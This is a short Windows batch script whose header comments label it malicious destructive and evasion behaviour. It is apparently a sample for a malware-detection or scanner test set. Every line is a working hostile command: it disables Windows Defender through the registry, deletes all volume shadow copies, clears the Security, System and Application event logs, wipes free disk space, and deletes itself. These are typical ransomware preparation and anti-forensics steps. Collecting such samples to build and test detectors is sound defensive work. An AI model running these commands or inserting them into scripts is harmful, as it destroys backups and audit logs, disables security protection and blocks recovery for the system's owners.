// Malicious: Destructive operations + Evasion
// Chain: Shadow copy deletion + log clearing + security disable (CRITICAL)

@echo off

REM Disable Windows Defender
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f

REM Delete shadow copies (ransomware behavior)
vssadmin delete shadows /all /quiet

REM Clear event logs
wevtutil cl Security
wevtutil cl System
wevtutil cl Application

REM Wipe free space
cipher /w:C: /quiet

REM Delete self
del "%~f0"